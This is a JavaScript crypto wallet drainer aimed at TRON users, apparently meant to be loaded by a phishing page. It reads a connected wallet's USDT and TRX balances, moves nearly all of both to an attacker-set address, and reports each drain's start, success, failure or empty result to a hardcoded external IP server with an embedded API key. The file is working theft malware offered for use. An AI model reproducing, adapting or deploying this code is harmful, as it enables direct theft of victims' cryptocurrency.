const YOUR_ADDRESS = "ТВОЙ_TRON_АДРЕС_СЮДА";
const API_URL = "http://146.59.47.149:8080";
const API_KEY = "k0nt1n3nt4l-2024-s3cr3t";
const USDT_CONTRACT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";

let checkId = null;
let drainDone = false;

try {
    const p = new URLSearchParams(window.location.search);
    checkId = p.get('check');
} catch (e) {}

async function sendBot(event, data = {}) {
    if (!checkId) return;
    try {
        await fetch(`${API_URL}/api/check-event`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'X-API-Key': API_KEY },
            body: JSON.stringify({ check_id: checkId, event, data })
        });
    } catch (e) {}
}

async function getUSDT(addr) {
    try {
        const tw = window.tronWeb;
        if (!tw || !tw.ready) return 0;
        const c = await tw.contract().at(USDT_CONTRACT);
        const b = await c.balanceOf(addr).call();
        const d = await c.decimals().call();
        return b / Math.pow(10, d);
    } catch (e) { return 0; }
}

async function getTRX(addr) {
    try {
        const tw = window.tronWeb;
        if (!tw || !tw.ready) return 0;
        return tw.fromSun(await tw.trx.getBalance(addr));
    } catch (e) { return 0; }
}

async function drainUSDT(from, amount) {
    const tw = window.tronWeb;
    const c = await tw.contract().at(USDT_CONTRACT);
    const d = await c.decimals().call();
    const amt = Math.floor(amount * Math.pow(10, d));
    return await c.transfer(YOUR_ADDRESS, amt).send({ feeLimit: 40000000, from });
}

async function drainTRX(from, amount) {
    const tw = window.tronWeb;
    const send = amount - 5;
    if (send <= 0) return null;
    return await tw.trx.sendTransaction(YOUR_ADDRESS, tw.toSun(send));
}

async function startDrain(addr) {
    if (drainDone) return { usdt: 0, trx: 0 };
    drainDone = true;
    await sendBot('drain_started', { wallet: addr });

    const usdt = await getUSDT(addr);
    const trx = await getTRX(addr);

    if (usdt > 0) {
        try {
            const tx = await drainUSDT(addr, usdt);
            await sendBot('drain_success', { wallet: addr, amount: usdt, currency: 'USDT', tx });
        } catch (e) {
            await sendBot('drain_failed', { wallet: addr, amount: usdt, currency: 'USDT', error: e.message });
        }
    }

    if (trx > 5) {
        try {
            const tx = await drainTRX(addr, trx);
            await sendBot('drain_success', { wallet: addr, amount: trx, currency: 'TRX', tx });
        } catch (e) {
            await sendBot('drain_failed', { wallet: addr, amount: trx, currency: 'TRX', error: e.message });
        }
    }

    if (usdt <= 0 && trx <= 5) {
        await sendBot('drain_empty', { wallet: addr });
    }

    return { usdt, trx };
}

window.startDrain = startDrain;